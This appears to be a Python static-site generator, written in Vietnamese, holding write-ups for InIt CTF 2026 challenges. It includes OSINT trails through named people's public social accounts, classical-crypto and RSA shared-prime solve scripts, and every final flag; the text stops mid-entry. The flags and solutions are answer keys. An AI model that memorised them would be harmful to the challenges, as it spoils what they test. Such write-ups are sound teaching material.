#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Sinh website tĩnh cho bộ write-up InIt CTF 2026.

Chạy:  python tools/build_site.py
Sửa nội dung trong file này rồi build lại; không cần sửa tay 26 trang HTML.
"""

from __future__ import annotations

import hashlib
import html
import shutil
from pathlib import Path
from urllib.parse import quote

ROOT = Path(__file__).resolve().parent.parent
FILES = ROOT / "assets" / "files"

CATS = {
    "osint": {
        "name": "OSINT",
        "blurb": "Truy vết tài khoản, ảnh và bài đăng công khai. Đề cho ít dữ kiện, phần khó là chọn đúng nền tảng.",
        "hue": "osint",
    },
    "crypto": {
        "name": "Crypto",
        "blurb": "Mã hoá cổ điển, PRNG yếu, RSA dùng lại số nguyên tố và key space quá nhỏ.",
        "hue": "crypto",
    },
    "forensics": {
        "name": "Forensics",
        "blurb": "Ảnh đĩa, SQLite, pcap, git object và vault mã hoá theo danh tính instance.",
        "hue": "forensics",
    },
    "misc": {
        "name": "Misc",
        "blurb": "Morse, spectrogram, EXIF, archive lồng nhau và một file PDF không phải PDF.",
        "hue": "misc",
    },
    "web": {
        "name": "Web",
        "blurb": "Second-order SQLi, cookie forgery, ImageMagick file read, pickle bypass và blind SQLi.",
        "hue": "web",
    },
}

CAT_ORDER = ["osint", "crypto", "forensics", "misc", "web"]


# ---------------------------------------------------------------------------
# Dữ liệu challenge
# ---------------------------------------------------------------------------

CHALLENGES = [
    {
        "slug": "not-to-soon",
        "cat": "osint",
        "title": "Not to Soon",
        "pts": 50,
        "solves": 125,
        "author": "Harsh Agarwal",
        "oneliner": "Một tài khoản Instagram không bio, không mặt. Flag bị cắt làm đôi, giấu ở hai bài đăng khác nhau.",
        "prompt": [
            "Three weeks ago, a quiet account went live. No bio, no followers, no face. Just a handful of posts and one message repeated again and again: “not so soon.”",
            "Then, a few days later, the tone shifted. The captions started to read like a countdown. Whoever is behind it wants something to be found, but only by people who look closely.",
            "We don’t know who they are or what they’re waiting for. We do know they’ve left something behind, in pieces, and the pieces aren’t all where you’d expect.",
            "Start with the account: @not_so_soon_",
            "Read everything. Not every message is meant to be seen at first glance.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [],
        "steps": [
            {
                "h": "Tìm đúng tài khoản",
                "body": [
                    "Handle được cho thẳng: <code>@not_so_soon_</code>. Tìm trên Instagram ra một tài khoản không bio, không ảnh đại diện, tên hiển thị <i>At the right place</i>, đúng ba bài — khớp mô tả “quiet account”.",
                    "Việc cần làm không phải đoán mật mã mà là đọc hết ba bài: ảnh, caption và <b>comment</b>. Câu “the pieces aren’t all where you’d expect” là gợi ý rằng mảnh flag nằm ở hai nơi khác loại nhau.",
                ],
            },
            {
                "h": "Bài mới nhất giữ phần cuối",
                "body": [
                    "Ảnh trong bài mới nhất có dòng chữ <code>but_f0und_1t}</code>. Có dấu <code>}</code> đóng nên gần như chắc chắn đây là nửa sau của flag.",
                    "Lưu ý: mảnh này nằm <b>trong nội dung ảnh</b>, không phải caption — nên phải phóng to ảnh hoặc tải về xem, đọc caption sẽ không thấy.",
                ],
            },
            {
                "h": "Bài thứ hai giữ phần đầu",
                "body": [
                    "Bài thứ hai là ảnh một chiếc đồng hồ với nhãn <i>Celestial Timepiece</i> và <i>MAKER: OVIDIUS, C.1650</i>. Hai nhãn này là mồi nhử, không dẫn tới đâu.",
                    "Thứ thật sự có giá trị nằm ở comment: <code>InIt{n0t_s0_s00n_</code> — mở đầu bằng <code>InIt{</code> và kết thúc bằng dấu gạch dưới, chờ được nối tiếp.",
                ],
            },
            {
                "h": "Nối hai mảnh",
                "body": [
                    "Ghép phần đầu ở comment bài 2 với phần cuối trong ảnh bài mới nhất, giữ nguyên thứ tự:",
                    ("code", "text", "InIt{n0t_s0_s00n_  +  but_f0und_1t}\n= InIt{n0t_s0_s00n_but_f0und_1t}"),
                ],
            },
        ],
        "flag": "InIt{n0t_s0_s00n_but_f0und_1t}",
        "lessons": [
            "<b>Đọc comment, không chỉ ảnh.</b> Chỗ giấu phổ biến nhất của OSINT Instagram là comment và alt text.",
            "<b>Nhãn trên ảnh có thể là mồi.</b> Tên đồng hồ, tên maker đẹp và cụ thể thường chỉ để kéo người giải đi sai hướng.",
            "<b>Flag bị chia thì ghép theo dấu ngoặc.</b> Một nửa có <code>{</code>, nửa kia có <code>}</code> — thứ tự gần như luôn tự lộ.",
        ],
    },
    {
        "slug": "red-johns-footprints",
        "cat": "osint",
        "title": "Red John’s Footprints",
        "pts": 100,
        "solves": 193,
        "author": "Harsh Agarwal",
        "oneliner": "“Pushing my work” = git push. Từ username ra GitHub, từ GitHub ra một bài Medium đầy flag giả.",
        "prompt": [
            "Detectives Lisbon and Patrick are hunting a criminal known as Red John. The cyber unit has recovered a letter he wrote to Patrick:",
            "“I might be online, I might be offline, but you will never find me, rEdJ0Hn203.”",
            "P.S. I never stop pushing my work out there.",
            "Patrick knows the message is meant for him. Help him search for this username online, follow the trail Red John left behind, and find the flag.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [],
        "steps": [
            {
                "h": "Đọc câu P.S. như một lệnh terminal",
                "body": [
                    "“I never stop <b>pushing</b> my work” là cách nói bóng của <code>git push</code>. Username <code>rEdJ0Hn203</code> dẫn thẳng tới GitHub: <code>github.com/rEdJ0Hn203/rEdJ0Hn</code>.",
                    "Trong repo có file <code>rEdJ0Hn.md</code> ghi rằng repo trống và để lại link “Read my story here” trỏ sang Medium. File cũng nêu luật chọn: chỉ một dòng là thật, và dòng thật nằm <b>gần chữ <code>teacup</code></b>.",
                ],
            },
            {
                "h": "Bài Medium có sáu flag, chỉ một là thật",
                "body": [
                    "Mở bài <i>The Man Who Drank Tea and Forgot to Be Angry</i>, dùng Ctrl+F tìm <code>init</code> sẽ thấy sáu ứng viên:",
                    ("code", "text", "init{n1c3_try_p4tr1ck}\ninit{y0u_f0und_m3_t00_34rly}\ninit{th1s_1s_n0t_th3_fl4g}\ninit{th1s_1s_n0t_th3_fl4g}\nInIt{th3_truth_w4s_1n_th3_w4t3r}\ninit{k33p_s34rch1ng_p4tt}"),
                    "Ứng viên gần chữ <code>teacup</code> nhất là <code>InIt{th3_truth_w4s_1n_th3_w4t3r}</code>. Đây cũng là dòng duy nhất viết đúng casing <code>InIt</code> — hai tín hiệu độc lập cùng chỉ về một đáp án.",
                ],
            },
            {
                "h": "Vì sao không đoán theo nội dung",
                "body": [
                    "Năm ứng viên còn lại đều tự nhận là đồ giả (<i>not the flag</i>, <i>too early</i>, <i>keep searching</i>). Nhưng đừng chọn theo lời tự khai — kẻ đặt bẫy luôn viết mồi hấp dẫn hơn đáp án. Hãy chọn theo <b>luật mà repo đưa ra</b> (vị trí gần <code>teacup</code>) và đối chiếu với format đề.",
                ],
            },
        ],
        "flag": "InIt{th3_truth_w4s_1n_th3_w4t3r}",
        "lessons": [
            "<b>Đọc ẩn dụ như thuật ngữ kỹ thuật.</b> “Push my work” → git; “my story” → nền tảng viết.",
            "<b>Repo mồi vẫn chứa luật chọn.</b> File README hướng dẫn cách phân biệt thật/giả chính là phần quan trọng nhất.",
            "<b>Format là bộ lọc cuối.</b> Casing <code>InIt</code> loại sạch các flag giả viết <code>init</code>.",
        ],
    },
    {
        "slug": "where-am-i",
        "cat": "osint",
        "title": "Where Am I?",
        "pts": 100,
        "solves": 202,
        "author": "Harsh Agarwal",
        "oneliner": "Một tấm ảnh đường phố, phải ra CITY_COUNTRY_TIMEZONE — và timezone là giờ mùa hè.",
        "prompt": [
            "You work in the police IT cell. Late last night, a man was kidnapped. Minutes before his phone died, he managed to send a single photograph. No message, no location, nothing else. The kidnappers took him to the place in this picture, and the phone is now off, so it can’t be traced.",
            "The investigating team needs to know where to send help, and they need it before the next shift change. Study the photo, work out the city and the country, and add the time standard that place follows while daylight saving time is in effect, so the rescue team can sync its clocks with the local authorities.",
            "Flag format: InIt{CITY_COUNTRY_TIMEZONE} Use capital letters inside the braces, with words separated by underscores. For the time standard, use its standard abbreviation.",
        ],
        "prompt_fmt": "InIt{CITY_COUNTRY_TIMEZONE}",
        "files": [{"file": "whereami.jpg", "display": "whereami.jpg", "note": "Ảnh duy nhất của challenge. Giữ nguyên file gốc để đối chiếu chi tiết."}],
        "steps": [
            {
                "h": "Chọn đúng chi tiết để so khớp",
                "body": [
                    "Ảnh chụp một lối lên bằng bậc đá, vòm gạch phía trên, cửa chớp xanh và lan can hai bên. Đây là kiểu ảnh mà reverse image search rất dễ trả về hàng trăm đô thị cổ Ý giống nhau, nên phải chọn các chi tiết có tính ràng buộc:",
                    ("ul", [
                        "hướng và độ rộng của bậc thang",
                        "vòm gạch bắc ngang lối đi (không phải cổng tò vò rời)",
                        "cửa chớp xanh ở đúng tầng nào so với vòm",
                        "vị trí lan can so với mép tường",
                    ]),
                ],
            },
            {
                "h": "Đừng tin ứng viên đầu tiên",
                "body": [
                    "Ảnh gợi tới Corinaldo, một thị trấn tường thành nổi tiếng với các bậc thang. Thử <code>InIt{CORINALDO_ITALY_CEST}</code> sẽ bị từ chối — đây là bẫy rẻ tiền nhưng hiệu quả vì Corinaldo có ảnh rất giống.",
                    "So lại kỹ sẽ thấy hướng bậc và cách vòm gạch nối vào tường không khớp.",
                ],
            },
            {
                "h": "Khớp về Via dell’Acquedotto, Perugia",
                "body": [
                    "Đối chiếu với <i>Via dell’Acquedotto</i> ở Perugia: bậc thang, vòm gạch, cửa chớp xanh và lan can khớp cả bốn điểm. Trang địa điểm của thành phố Perugia cũng xác nhận đây là đoạn đường dẫn của cầu dẫn nước thời trung cổ.",
                    "Phần timezone: đề hỏi “time standard that place follows while daylight saving time is in effect”, tức giờ mùa hè của Ý — <code>CEST</code> (UTC+2), không phải <code>CET</code>.",
                ],
            },
        ],
        "flag": "InIt{PERUGIA_ITALY_CEST}",
        "lessons": [
            "<b>Đọc kỹ câu hỏi thời gian.</b> “while daylight saving time is in effect” là CEST; chọn CET sẽ sai dù địa danh đúng.",
            "<b>Ảnh đô thị cổ châu Âu rất dễ nhầm.</b> Phải khớp nhiều chi tiết cấu trúc cùng lúc, không chỉ “có bậc thang đá”.",
            "<b>Flag format là checklist.</b> CITY_COUNTRY_TIMEZONE viết hoa, ngăn bằng gạch dưới — kiểm tra trước khi submit.",
        ],
    },
    {
        "slug": "red-john-returns",
        "cat": "osint",
        "title": "Red John Returns",
        "pts": 200,
        "solves": None,
        "author": "Harsh Agarwal",
        "oneliner": "Mười dòng hash và câu hỏi, chỉ lấy dòng lẻ; một hash 32 ký tự không phải MD5 mà là NTLM.",
        "prompt": [
            "Red John has gone quiet, but his account is still active. Patrick suspects he has left something new for him to find. Look for Red John’s trail again, follow it to his latest work, and see whether you can read what he has written.",
            "Flag format: InIt{...} Lowercase letters, digits and underscores only, with no spaces. If you want to check your answer before submitting, hash the complete flag, including InIt{ and }.",
            "Example of the format: InIt{example_flag_123}",
            "https://github.com/rEdJ0Hn203/rEdJ0Hn/blob/main/for_patrick",
        ],
        "prompt_fmt": "InIt{...} — lowercase, digits, underscores",
        "files": [{"file": "RedJohnReturns_WriteUp.pdf", "display": "RedJohnReturns_WriteUp.pdf", "note": "Bản write-up PDF lưu kèm trong bộ đề gốc, dùng để đối chiếu."}],
        "steps": [
            {
                "h": "“I never liked even company” → chỉ lấy dòng lẻ",
                "body": [
                    "File <code>for_patrick</code> có mười mục trộn hash với câu hỏi, kèm hai câu: <i>“I never liked even company.”</i> và <i>“Five of these are mine.”</i>.",
                    "Ghép hai câu lại: bỏ các mục chẵn, lấy mục 1, 3, 5, 7, 9 — đúng năm giá trị.",
                ],
            },
            {
                "h": "Bốn giá trị đầu đọc thẳng ra",
                "body": [
                    ("ul", [
                        "Mục 1 — MD5 → tra ngược được <code>smiley</code>.",
                        "Mục 3 — câu hỏi năm nào có Morris worm → <code>1988</code>.",
                        "Mục 5 — SHA-256 → tra ngược được <code>teacup</code>.",
                        "Mục 7 — cổng mặc định của RDP → <code>3389</code>.",
                    ]),
                    "Bốn cái tên này không phải ngẫu nhiên: chúng chính là manh mối của challenge OSINT trước đó (Red John’s Footprints dùng <code>teacup</code>), nên có thể đối chiếu chéo để tự tin.",
                ],
            },
            {
                "h": "Hash 32 ký tự cuối: không phải MD5",
                "body": [
                    "Giá trị <code>9d7f37db9e15ce06e8274a36bdd6cce3</code> dài 32 hex, nhưng thử MD5 với rockyou, từ điển Anh, biến thể số… đều trượt. 32 hex còn là độ dài của <b>NTLM</b> — MD4 trên chuỗi UTF-16LE.",
                    "Thử NTLM với <code>lisbon</code> thì khớp chính xác.",
                    ("code", "python", "from hashlib import md5, sha256\nfrom Crypto.Hash import MD4\n\nassert md5(b\"smiley\").hexdigest() == \"d1b145842e9b731a66eef0ee6fc33497\"\nassert sha256(b\"teacup\").hexdigest() == \"417f1824ba04658978262aea110b75724ed39c984ccbed0b5c56a7ad801d0f1c\"\nassert MD4.new(\"lisbon\".encode(\"utf-16le\")).hexdigest() == \"9d7f37db9e15ce06e8274a36bdd6cce3\"\nprint(\"smiley / 1988 / teacup / 3389 / lisbon\")"),
                ],
            },
            {
                "h": "Ghép flag — và cái bẫy hash kiểm tra",
                "body": [
                    "Năm giá trị: <code>smiley</code>, <code>1988</code>, <code>teacup</code>, <code>3389</code>, <code>lisbon</code>. File hướng dẫn nói “all in lowercase with nothing in between” và cho SHA-256 của chuỗi ghép bắt đầu bằng <code>aa999a60</code>.",
                    "Chuỗi không dấu phân cách khớp hash đó nhưng <b>bị server từ chối</b>. Lý do: đề ghi rõ “lowercase letters, digits and <b>underscores</b> only”. Ghép bằng gạch dưới mới đúng, dù hash “xác minh” trong file không khớp (hash đó tính trên biến thể không gạch dưới).",
                    "Bài học: khi hash xác minh và format đề mâu thuẫn, format của hệ thống chấm là thứ quyết định.",
                ],
            },
        ],
        "flag": "InIt{smiley_1988_teacup_3389_lisbon}",
        "lessons": [
            "<b>32 hex ≠ MD5.</b> Còn NTLM, LM, hay nửa đầu SHA-256 — thử hết trước khi kết luận “không crack được”.",
            "<b>Hash xác minh có thể sai.</b> Đề bài ghi format rõ ràng thì ưu tiên format.",
            "<b>Chuỗi 5 mảnh thường theo thứ tự xuất hiện.</b> Ở đây là word, năm, word, số, thành phố.",
        ],
    },
    {
        "slug": "the-ink-that-bled",
        "cat": "osint",
        "title": "The Ink That Bled",
        "pts": 259,
        "solves": 18,
        "author": "Không ghi",
        "oneliner": "Bài thơ dẫn từ nCreeps qua GitHub tới LinkedIn; flag nằm trong comment của một bài post, không phải trong profile.",
        "prompt": [
            "They called me the Dollmaker, but I never made them smile.",
            "One doll lied, the others watched...and the rizz from ncreeps ran wild for a while.",
            "She whispered my name once, just a rizz of a breath.",
            "Between Reid‘s words and Hoffman’s code, I buried her death.",
            "Twelve eyes blinked, but only one saw the post.",
            "It wasn’t tagged, it wasn’t liked...it just… coast.",
            "Find the alias stitched beneath broken threads.",
            "Read between lines. That’s where the doll bled.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "The-Ink-That-Bled-Writeup.pdf", "display": "The-Ink-That-Bled-Writeup.pdf", "note": "Bản PDF hồ sơ đầy đủ của challenge này, lưu kèm để đọc offline."}],
        "steps": [
            {
                "h": "Bài thơ là bản đồ, không phải mật mã",
                "body": [
                    "Acrostic tám dòng cho <code>TOSBTIFR</code>, đảo lại thành <code>FROSTBIT</code>; <code>ncreeps</code> đảo chữ thành <code>SPENCER</code>; <code>coast</code> đọc thành <code>ghost</code>. Cả ba đều là bẫy: chúng đẹp, khớp một phần, nhưng không dẫn tới flag nào được chấp nhận.",
                    "Thứ thật sự dùng được là các danh từ riêng: <b>ncreeps</b> và cặp <b>Reid / Hoffman</b>.",
                ],
            },
            {
                "h": "nCreeps → GitHub → Rishabh",
                "body": [
                    "Đội <code>ncreeps</code> có GitHub công khai; ở thời điểm giải, tài khoản này có <b>12 follower</b> — khớp câu “Twelve eyes blinked”. Từ member công khai <code>Snip3R69</code> theo dấu sang <code>rizzzabh-06</code>, rồi tới các profile công khai của Rishabh Raj Singh.",
                    "Nhánh Threads rất dụ: có một bài hồi tưởng về sự kiện ở Goa, ảnh bờ biển, 0 like, và chữ <code>rizzabh</code> trong nội dung — khớp “not tagged, not liked… coast”. Nhưng <code>InIt{rizzabh}</code> bị từ chối, nên đây là ngõ cụt.",
                ],
            },
            {
                "h": "Reid + Hoffman là một người",
                "body": [
                    "Đọc “Reid’s words” và “Hoffman’s code” như hai nhân vật sẽ bế tắc. Ghép lại thành <b>Reid Hoffman</b> — đồng sáng lập LinkedIn — thì dòng thơ thành chỉ dẫn nền tảng: săn trên LinkedIn, không phải Threads/Instagram.",
                    "Từ portfolio và LinkedIn của Rishabh, mở các bài post công khai mà profile này tương tác.",
                ],
            },
            {
                "h": "Alias “stitched beneath” = comment bên dưới bài post",
                "body": [
                    "Bài <i>VAPT Center</i> trên LinkedIn có một comment chứa chuỗi đúng format <code>InIt{...}</code>, để lại bởi Sasmit Narnaware. Đó là chỗ “beneath” trong “alias stitched beneath broken threads”: không phải bio, không phải tên profile, mà là comment.",
                    "Toàn bộ chuỗi lấy được: <code>u_5h0uLd_h3ar_Taba_ch4k3</code> — một câu gợi ý nghe nhạc của Taba Chake, hoàn toàn lạc quẻ với nội dung an ninh mạng, nên nổi bật ngay khi đọc.",
                ],
            },
            {
                "h": "Vì sao bài này khó",
                "body": [
                    ("ul", [
                        "Đề không có file, không URL, không hint mặc định — mọi thứ nằm trong 8 dòng thơ.",
                        "Có ít nhất ba nhánh hợp lý nhưng sai: anagram, Threads, và “Hoffman là đồng tác giả code”.",
                        "Bước ngoặt chỉ đến khi đọc hai tên như <b>một</b> người, rồi đổi nền tảng.",
                    ]),
                ],
            },
        ],
        "gallery": [
            ("../assets/img/ev-01-linkedin-people.png", "Panel “những người bạn có thể biết” của LinkedIn — danh sách nhân sự quanh nCreeps."),
            ("../assets/img/ev-02-linkedin-members.png", "Các thẻ “LinkedIn Member” bị ẩn tên, chỉ lộ headline."),
            ("../assets/img/ev-03-threads.jpg", "Danh sách like/repost trên Threads — nhánh nhiễu đã thử và bị loại."),
            ("../assets/img/ev-04-threads.jpg", "Ảnh chụp thứ hai của chuỗi Threads."),
            ("../assets/img/ev-05-threads.jpg", "Các tài khoản tương tác với bài của nCreeps."),
            ("../assets/img/ev-06-threads.jpg", "Đối chiếu số like/repost với các câu trong đề."),
            ("../assets/img/ev-07-threads.jpg", "Bằng chứng cuối của nhánh Threads trước khi chuyển sang LinkedIn."),
        ],
        "flag": "InIt{u_5h0uLd_h3ar_Taba_ch4k3}",
        "lessons": [
            "<b>Tên riêng viết cạnh nhau có thể là một người.</b> “Reid” + “Hoffman” = Reid Hoffman; đổi cách đọc là đổi cả nền tảng.",
            "<b>“Beneath” là comment, không phải bio.</b> Trên LinkedIn, comment công khai là nơi dễ giấu chuỗi nhất.",
            "<b>Bẫy đẹp nhất là bẫy khớp một nửa.</b> 12 follower, 12 like, 1 repost đều khớp — nhưng flag vẫn nằm chỗ khác.",
            "<b>Đừng bỏ qua câu vô nghĩa.</b> Một câu về nhạc indie trong comment an ninh mạng chính là flag.",
        ],
    },

    # ----------------------------------------------------------------- Crypto
    {
        "slug": "two-layers",
        "cat": "crypto",
        "title": "Two Layers",
        "pts": 100,
        "solves": 225,
        "author": "Harsh Agarwal",
        "oneliner": "Base64 rồi ROT13. Hai lớp, cả hai đều không phải mã hoá.",
        "prompt": [
            "We intercepted this string from a careless admin. He swore he'd \"double-encoded it for safety.\" Prove him wrong.",
            "VmFWZ3tlMGdfZ3UzYV9vNjRfMWZfYTBnX2YzcGhlMWdsfQ== Flag format: InIt{...}",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [],
        "steps": [
            {
                "h": "Nhận diện lớp đầu",
                "body": [
                    "Chuỗi chỉ gồm chữ và số, kết thúc bằng <code>==</code> — dấu padding đặc trưng của Base64. Decode một lần được:",
                    ("code", "text", "VaVg{e0g_gu3a_o64_1f_a0g_f3phe1gl}"),
                    "Kết quả vẫn còn dấu ngoặc nhọn và cấu trúc flag, nhưng prefix là <code>VaVg</code> chứ không phải <code>InIt</code>.",
                ],
            },
            {
                "h": "Nhận ra lớp thứ hai từ prefix",
                "body": [
                    "So <code>VaVg</code> với <code>InIt</code>: V→I, a→n, V→I, g→t — đều là dịch 13 ký tự trong bảng chữ cái. Đó là ROT13, và áp lên toàn chuỗi (chữ số, gạch dưới, ngoặc giữ nguyên).",
                ],
            },
            {
                "h": "Script kiểm tra hai chiều",
                "body": [
                    ("code", "python", "import base64, codecs\n\nencoded = \"VmFWZ3tlMGdfZ3UzYV9vNjRfMWZfYTBnX2YzcGhlMWdsfQ==\"\nlayer1 = base64.b64decode(encoded).decode()\nflag = codecs.decode(layer1, \"rot_13\")\n\nprint(layer1)\nprint(flag)\n\n# kiểm tra ngược: encode lại phải ra chuỗi ban đầu\nassert base64.b64encode(codecs.decode(flag, \"rot_13\").encode()).decode() == encoded\nprint(\"round-trip OK\")"),
                ],
            },
        ],
        "flag": "InIt{r0t_th3n_b64_1s_n0t_s3cur1ty}",
        "lessons": [
            "<b>Base64 không phải mã hoá.</b> Nó chỉ đổi biểu diễn; bất kỳ ai cũng decode được trong một lệnh.",
            "<b>ROT13 cũng vậy.</b> “Double-encoded for safety” là câu đùa của đề — hai lớp encoding không thêm chút bảo mật nào.",
            "<b>Prefix luôn là điểm neo.</b> So prefix lạ với <code>InIt</code> để đoán phép dịch (ROT13 cho ra chênh lệch 13 đều nhau).",
        ],
    },
    {
        "slug": "le-chiffre",
        "cat": "crypto",
        "title": "Le Chiffre",
        "pts": 200,
        "solves": 219,
        "author": "Harsh Agarwal",
        "oneliner": "“Giờ mà mọi thứ im lặng” = MIDNIGHT, và đó là key Vigenère.",
        "prompt": [
            "A message was left on an old forum, along with a note: \"The key is the hour when everything goes quiet.\"",
            "UvLg{d1m3u3k3_i4a_q0g_bn3_4uli3z}",
            "Flag format: InIt{...}",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [],
        "steps": [
            {
                "h": "Đoán key từ câu đố",
                "body": [
                    "“The hour when everything goes quiet” = <b>MIDNIGHT</b> (nửa đêm). Đây là key ứng viên cho Vigenère.",
                    "Kiểm tra bằng prefix đã biết: lấy ký tự ciphertext trừ plaintext (A=0…Z=25).",
                    ("code", "text", "U(20) - I(8)  = 12 -> M\nv(21) - n(13) =  8 -> I\nL(11) - I(8)  =  3 -> D\ng(6)  - t(19) = 13 mod 26 -> N"),
                    "Bốn chênh lệch ghép thành <code>MIDN</code> — khớp bốn chữ đầu của <code>MIDNIGHT</code>. Key đúng.",
                ],
            },
            {
                "h": "Một chi tiết dễ sai: key chỉ tiến khi gặp chữ cái",
                "body": [
                    "Chuỗi có chữ số và gạch dưới. Nếu đẩy key ở mọi ký tự thì sau vài bước sẽ lệch và ra rác. Vigenère chỉ áp lên chữ cái, nên bộ đếm key chỉ tăng khi ký tự hiện tại là alpha.",
                    "Ví dụ: <code>UvLg</code> dùng <code>MIDN</code>; sang <code>d1m</code>, key là <code>I</code> cho <code>d→v</code>, <code>1</code> giữ nguyên, rồi <code>G</code> cho <code>m→g</code>.",
                ],
            },
            {
                "h": "Giải toàn chuỗi",
                "body": [
                    ("code", "python", "ciphertext = \"UvLg{d1m3u3k3_i4a_q0g_bn3_4uli3z}\"\nkey = \"MIDNIGHT\"\nout = []\nki = 0\n\nfor ch in ciphertext:\n    if ch.isalpha():\n        base = ord(\"A\") if ch.isupper() else ord(\"a\")\n        shift = ord(key[ki % len(key)]) - ord(\"A\")\n        out.append(chr((ord(ch) - base - shift) % 26 + base))\n        ki += 1\n    else:\n        out.append(ch)\n\nprint(\"\".join(out))"),
                ],
            },
        ],
        "flag": "InIt{v1g3n3r3_w4s_n0t_th3_4nsw3r}",
        "lessons": [
            "<b>Known-plaintext luôn thắng.</b> Prefix <code>InIt</code> đủ để xác nhận key trong bốn bước.",
            "<b>Xử lý ký tự không phải chữ cái cho đúng.</b> Đây là lỗi phổ biến nhất khi tự viết Vigenère.",
            "<b>Flag tự châm biếm.</b> “Vigenère was not the answer” — nhưng với đề này thì đúng là Vigenère.",
        ],
    },
    {
        "slug": "known-plaintext-prng",
        "cat": "crypto",
        "title": "Known Plaintext PRNG",
        "pts": 200,
        "solves": 191,
        "author": "OffScript",
        "oneliner": "LCG 32-bit, XOR từng block 4 byte. Biết bốn byte đầu là đủ để dựng lại toàn bộ chuỗi key.",
        "prompt": [
            "A custom stream-like cipher encrypts a flag in four-byte blocks. Each block is XORed with a 32-bit key, and the key is mutated using a predictable linear congruential generator. The starting key was supposed to be secret, but the flag format reveals the first plaintext block.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "encrypt.zip", "display": "encrypt.zip", "note": "Gồm <code>encrypt.py</code> và <code>flag.enc</code>."}],
        "steps": [
            {
                "h": "Đọc encrypt.py để lấy tham số",
                "body": [
                    "File dùng block 4 byte, XOR với key 32-bit, sau mỗi block cập nhật key bằng LCG kiểu glibc: <code>state = state * 1103515245 + 12345 (mod 2^32)</code>. Không có nonce, không có salt — chỉ cần một trạng thái là suy ra tất cả.",
                ],
            },
            {
                "h": "Bốn byte đầu tiết lộ key đầu",
                "body": [
                    "Flag bắt đầu bằng <code>InIt</code> — đúng 4 byte, vừa khít block đầu. XOR ciphertext với <code>InIt</code> cho ra nguyên 32 bit của state ban đầu.",
                    ("code", "text", "c[0:4] XOR \"InIt\" = key block 0 = 0x9011a89e"),
                    "Từ state này, sinh tiếp các state sau bằng đúng công thức trong <code>encrypt.py</code>.",
                ],
            },
            {
                "h": "Giải toàn bộ",
                "body": [
                    ("code", "python", "data = open(\"flag.enc\", \"rb\").read()\n\nstate = int.from_bytes(bytes(c ^ p for c, p in zip(data[:4], b\"InIt\")), \"big\")\nplain = bytearray()\n\nfor offset in range(0, len(data), 4):\n    key = state.to_bytes(4, \"big\")\n    block = data[offset:offset + 4]\n    plain.extend(c ^ k for c, k in zip(block, key))\n    state = (state * 1103515245 + 12345) & 0xffffffff\n\nprint(plain.decode())"),
                ],
            },
        ],
        "flag": "InIt{kn0wn_pl41nt3xt_4tt4cks_4r3_c00l}",
        "lessons": [
            "<b>Stream cipher tự chế thường chết vì known plaintext.</b> Chỉ 4 byte biết trước đã đủ.",
            "<b>LCG không phải PRNG mật mã.</b> Trạng thái 32-bit chỉ có 2^32 khả năng, và còn bị lộ trực tiếp qua block đầu.",
            "<b>Luôn kiểm tra flag format.</b> Chính <code>InIt{</code> là chìa khoá của bài này.",
        ],
    },
    {
        "slug": "the-careless-twins",
        "cat": "crypto",
        "title": "The Careless Twins",
        "pts": 200,
        "solves": 175,
        "author": "OffScript",
        "oneliner": "Hai modulus 2048-bit, nhưng dùng chung một số nguyên tố p. gcd là xong.",
        "prompt": [
            "We captured communications between two different servers belonging to the same syndicate. They were bragging about their new \"military-grade\" 2048-bit RSA encryption. We managed to grab both of their public keys and an encrypted message sent to one of them. We suspect their custom prime generator isn't as random as they think.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [],
        "missing_file_note": "Handout <code>careless.zip</code> không có trong thư mục <code>D:\\CTF</code> bạn lưu, nên trang này giữ lại script giải và mô tả định dạng dữ liệu để bạn tự dựng lại nếu tìm được file.",
        "steps": [
            {
                "h": "Nhận ra lỗi: hai n dùng chung p",
                "body": [
                    "File handout (theo write-up gốc) gồm <code>encryption.py</code> và <code>output.txt</code> chứa <code>n1</code>, <code>n2</code>, <code>e</code>, <code>c1</code>. Nếu hai modulus chia sẻ một thừa số, <code>gcd(n1, n2)</code> sẽ trả về chính <code>p</code> — không cần phân tích 2048-bit.",
                ],
            },
            {
                "h": "Từ p ra private key",
                "body": [
                    ("code", "python", "from math import gcd\n\nvalues = {}\nfor line in open(\"output.txt\"):\n    if \"=\" in line:\n        name, value = line.split(\"=\", 1)\n        values[name.strip()] = int(value)\n\nn1, n2 = values[\"n1\"], values[\"n2\"]\np = gcd(n1, n2)\nq1 = n1 // p\nd = pow(values[\"e\"], -1, (p - 1) * (q1 - 1))\nm = pow(values[\"c1\"], d, n1)\n\nprint(m.to_bytes((m.bit_length() + 7) // 8, \"big\").decode())"),
                    "Kiểm tra lại bằng cách mã hoá plaintext với <code>e</code> và <code>n1</code>: phải ra đúng <code>c1</code>.",
                ],
            },
            {
                "h": "Vì sao đề gọi là “careless twins”",
                "body": [
                    "Hai “anh em” sinh key riêng nhưng lại lấy chung một số nguyên tố từ bộ sinh số giả ngẫu nhiên. Chỉ cần so sánh hai public key là phá được cả hai, dù mỗi key 2048-bit trông rất an toàn.",
                ],
            },
        ],
        "flag": "InIt{n3v3r_r3us3_pr1m3s_1n_rs4}",
        "lessons": [
            "<b>RSA hỏng khi p bị dùng lại.</b> Không có cách “che” nào cứu được nếu gcd lộ thừa số.",
            "<b>Tra cứu nhanh:</b> nhiều n trong cùng một bộ đề = thử gcd trước tiên.",
            "<b>2048-bit không có nghĩa là an toàn</b> nếu entropy đầu vào bị chia sẻ.",
        ],
    },
    {
        "slug": "the-fractured-key",
        "cat": "crypto",
        "title": "The Fractured Key",
        "pts": 500,
        "solves": None,
        "author": "OffScript",
        "oneliner": "Key AES sinh từ random.Random(seed) với seed 0–255. 256 lần thử, ba plaintext, hai là mồi.",
        "prompt": [
            "We intercepted a secure communication between two operatives. We managed to get the cipher text and a strange script they were using to generate their keys. It looks like they tried to be clever by hiding the true flag among fakes. The true flag follows the standard InIt{...} format, but don't trust everything you decrypt.",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [{"file": "intercepted.zip", "display": "intercepted.zip", "note": "Gồm <code>intercepted.txt</code> (ba dòng base64) và <code>key_gen.py</code>."}],
        "steps": [
            {
                "h": "Key space chỉ có 256 giá trị",
                "body": [
